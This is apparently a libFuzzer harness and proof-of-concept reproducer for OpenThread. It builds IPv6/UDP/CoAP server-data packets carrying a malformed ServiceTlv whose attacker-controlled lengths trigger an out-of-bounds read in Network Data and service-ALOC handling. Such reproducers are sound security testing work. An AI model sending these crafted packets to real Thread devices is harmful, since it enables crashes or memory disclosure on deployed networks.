#include <cstdint>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>

#include <stddef.h>
#include <openthread/instance.h>
#include <openthread/ip6.h>
#include <openthread/link.h>
#include <openthread/message.h>
#include <openthread/thread.h>
#include <openthread/thread_ftd.h>
#include <openthread/types.h>
#include "common/code_utils.hpp"

extern "C" void FuzzerPlatformInit(void);

// Build an IPv6 + UDP + CoAP "server data" (a/sd) datagram carrying a malformed
// Network Data payload with a ServiceTlv whose Service Data Length drives the
// out-of-bounds read.  The destination is set to a Service ALOC so that, after
// the leader registers the bad Network Data, later mesh-forwarder destination
// resolution (GetDestinationRlocByServiceAloc) walks the same malformed TLVs.

static void AppendU16(uint8_t *&p, uint16_t v)
{
    *p++ = static_cast<uint8_t>(v >> 8);
    *p++ = static_cast<uint8_t>(v & 0xff);
}

extern "C" int LLVMFuzzerTestOneInput(const uint8_t *data, size_t size)
{
    static bool initialized = false;
    if (!initialized)
    {
        FuzzerPlatformInit();
        initialized = true;
    }

    if (size < 4)
    {
        return 0;
    }

    // Carve the controlling fields for the malformed ServiceTlv.
    uint8_t serviceTlvLen      = data[0]; // outer ServiceTlv length (attacker-controlled)
    uint8_t serviceDataLen     = data[1]; // ServiceData length byte (read by GetServiceDataLength)
    uint8_t serviceDataByte    = data[2]; // first service data byte
    uint8_t subTlvFiller       = data[3]; // filler to shape sub-TLV region

    const uint8_t *payload = data + 4;
    size_t payloadLen = size - 4;

    otInstance *instance = otInstanceInitSingle();
    if (instance == NULL)
    {
        return 0;
    }

    otLinkSetPanId(instance, 0xdead);
    otIp6SetEnabled(instance, true);
    otThreadSetEnabled(instance, true);
    otThreadBecomeLeader(instance);

    // ------------------------------------------------------------------
    // Assemble the CoAP "server data" request body (Network Data TLVs).
    //
    // Network Data TLV header: type(1) length(1)
    //   ServiceTlv uses type=kTypeService (6), with the T/S flags and a
    //   Service Data Length byte in its body, followed by sub-TLVs.
    //
    // We build a ServiceTlv deliberately whose declared length / service
    // data length point sub-TLVs beyond the buffer, which is the root cause.
    // ------------------------------------------------------------------

    uint8_t netData[128];
    uint8_t *nd = netData;

    // ServiceTlv: type nibble is 6 (kTypeService) << 1; set T flag bit.
    const uint8_t kTypeService = 6;
    *nd++ = static_cast<uint8_t>((kTypeService << 1) | 0x01); // type + stable
    *nd++ = serviceTlvLen;                                    // length (attacker-controlled)

    // ServiceTlv body: flags/ServiceId byte, then Service Data Length byte,
    // then service data, then (truncated) sub-TLVs.
    *nd++ = 0x80;             // T flag set, thread enterprise number implied
    *nd++ = serviceDataLen;   // Service Data Length  -> read by GetServiceDataLength
    *nd++ = serviceDataByte;  // one byte of service data
    *nd++ = subTlvFiller;     // start of what the code will treat as sub-TLVs

    size_t netDataLen = static_cast<size_t>(nd - netData);

    // ------------------------------------------------------------------
    // Build the CoAP header (confirmable POST to "a/sd").
    // ------------------------------------------------------------------
    uint8_t coap[64];
    uint8_t *c = coap;

    *c++ = 0x40;        // Ver=1, Type=CON(0), TKL=0
    *c++ = 0x02;        // Code = 0.02 (POST)
    *c++ = 0x00;        // Message ID high
    *c++ = 0x01;        // Message ID low

    // Uri-Path option "a"  (option number 11 = URI_PATH)
    *c++ = static_cast<uint8_t>((11 << 4) | 1); // delta 11, len 1
    *c++ = 'a';
    // Uri-Path option "sd" (delta 0, len 2)
    *c++ = static_cast<uint8_t>((0 << 4) | 2);
    *c++ = 's';
    *c++ = 'd';
    // Payload marker
    *c++ = 0xff;

    // Append network-data payload after payload marker.
    memcpy(c, netData, netDataLen);
    c += netDataLen;
    // Also splice some fuzz bytes to let mutation reach the parser.
    size_t extra = payloadLen < 16 ? payloadLen : 16;
    if (sizeof(coap) - static_cast<size_t>(c - coap) >= extra)
    {
        memcpy(c, payload, extra);
        c += extra;
    }

    size_t coapLen = static_cast<size_t>(c - coap);

    // ------------------------------------------------------------------
    // Build UDP header. Thread management uses the leader/CoAP UDP port.
    // We cannot easily compute the Thread management port constant from the
    // public API, so use the well-known MM port 61631 (0xF0BF) that the
    // reference PoC bytes also use ("ff f0 bf").
    // ------------------------------------------------------------------
    uint8_t udp[8];
    uint8_t *u = udp;
    AppendU16(u, 0xf0bf); // src port
    AppendU16(u, 0xf0bf); // dst port (Thread management CoAP)
    uint16_t udpTotal = static_cast<uint16_t>(8 + coapLen);
    AppendU16(u, udpTotal); // length
    AppendU16(u, 0x0000);   // checksum (fuzz build is unsafe-for-production)

    // ------------------------------------------------------------------
    // Build the IPv6 header. Destination = Service ALOC within the mesh-local
    // prefix. otThreadGetMeshLocalPrefix returns the raw prefix bytes.
    // ------------------------------------------------------------------
    const otMeshLocalPrefix *mlPrefix = otThreadGetMeshLocalPrefix(instance);

    uint8_t ip6[40];
    memset(ip6, 0, sizeof(ip6));

    uint16_t ip6PayloadLen = static_cast<uint16_t>(8 + coapLen);

    ip6[0] = 0x60; // version 6
    ip6[1] = 0x00;
    ip6[2] = 0x00;
    ip6[3] = 0x00;
    ip6[4] = static_cast<uint8_t>(ip6PayloadLen >> 8);
    ip6[5] = static_cast<uint8_t>(ip6PayloadLen & 0xff);
    ip6[6] = 17;   // next header = UDP
    ip6[7] = 64;   // hop limit

    // Source address: mesh-local based RLOC-ish address.
    if (mlPrefix != NULL)
    {
        memcpy(&ip6[8], mlPrefix->m8, 8);  // first 8 bytes = ML prefix
    }
    // Interface identifier for source (00:00:00:ff:fe:00:xxxx)
    ip6[16 + 0] = 0x00;
    ip6[16 + 1] = 0x00;
    ip6[16 + 2] = 0x00;
    ip6[16 + 3] = 0xff;
    ip6[16 + 4] = 0xfe;
    ip6[16 + 5] = 0x00;
    ip6[16 + 6] = 0x12;
    ip6[16 + 7] = 0x34;

    // Destination address: mesh-local prefix + Service ALOC interface id.
    // ALOC pattern: 0000:00ff:fe00:xxxx where xxxx is in the service ALOC
    // range (0xfc10..0xfc2f).  We select the low bits from the fuzz input so
    // the fuzzer can explore the service-ALOC destination space.
    uint16_t aloc16 = 0xfc10 | (data[0] & 0x1f);
    if (mlPrefix != NULL)
    {
        memcpy(&ip6[24], mlPrefix->m8, 8);
    }
    ip6[24 + 8 + 0] = 0x00;
    ip6[24 + 8 + 1] = 0x00;
    ip6[24 + 8 + 2] = 0x00;
    ip6[24 + 8 + 3] = 0xff;
    ip6[24 + 8 + 4] = 0xfe;
    ip6[24 + 8 + 5] = 0x00;
    ip6[24 + 8 + 6] = static_cast<uint8_t>(aloc16 >> 8);
    ip6[24 + 8 + 7] = static_cast<uint8_t>(aloc16 & 0xff);

    // ------------------------------------------------------------------
    // Compose the full datagram and send it through the public IPv6 API.
    // Two passes: first seed the leader's Network Data with the malformed
    // ServiceTlv (server-data POST), which exercises RlocLookup/RegisterNetworkData;
    // then a second send toward the Service ALOC destination exercises the
    // mesh-forwarder service-ALOC resolution path (H7).
    // ------------------------------------------------------------------
    otError error;

    // Pass 1: server data registration POST (destination = ALOC, but the
    // CoAP a/sd resource handler runs regardless and seeds Network Data).
    {
        otMessage *message = otIp6NewMessage(instance, false);
        if (message != NULL)
        {
            error = OT_ERROR_NONE;
            if (otMessageAppend(message, ip6, sizeof(ip6)) == OT_ERROR_NONE &&
                otMessageAppend(message, udp, sizeof(udp)) == OT_ERROR_NONE &&
                otMessageAppend(message, coap, static_cast<uint16_t>(coapLen)) == OT_ERROR_NONE)
            {
                error = otIp6Send(instance, message);
                message = NULL;
            }
            if (message != NULL)
            {
                otMessageFree(message);
            }
        }
    }

    // Pass 2: a plain datagram toward the service ALOC so the mesh forwarder
    // must resolve the destination via GetDestinationRlocByServiceAloc, which
    // walks the (now malformed) stored ServiceTlvs.
    {
        // Rebuild with a tiny UDP payload so forwarding/resolution runs.
        uint8_t ip6b[40];
        memcpy(ip6b, ip6, sizeof(ip6b));
        uint8_t udpb[8];
        memcpy(udpb, udp, sizeof(udpb));
        uint8_t body[4] = {0x01, 0x02, 0x03, 0x04};

        uint16_t p2PayloadLen = static_cast<uint16_t>(8 + sizeof(body));
        ip6b[4] = static_cast<uint8_t>(p2PayloadLen >> 8);
        ip6b[5] = static_cast<uint8_t>(p2PayloadLen & 0xff);

        uint16_t udpTotal2 = static_cast<uint16_t>(8 + sizeof(body));
        udpb[4] = static_cast<uint8_t>(udpTotal2 >> 8);
        udpb[5] = static_cast<uint8_t>(udpTotal2 & 0xff);

        otMessage *message = otIp6NewMessage(instance, false);
        if (message != NULL)
        {
            if (otMessageAppend(message, ip6b, sizeof(ip6b)) == OT_ERROR_NONE &&
                otMessageAppend(message, udpb, sizeof(udpb)) == OT_ERROR_NONE &&
                otMessageAppend(message, body, sizeof(body)) == OT_ERROR_NONE)
            {
                error = otIp6Send(instance, message);
                message = NULL;
            }
            if (message != NULL)
            {
                otMessageFree(message);
            }
        }
    }

    (void)error;

    otInstanceFinalize(instance);
    return 0;
}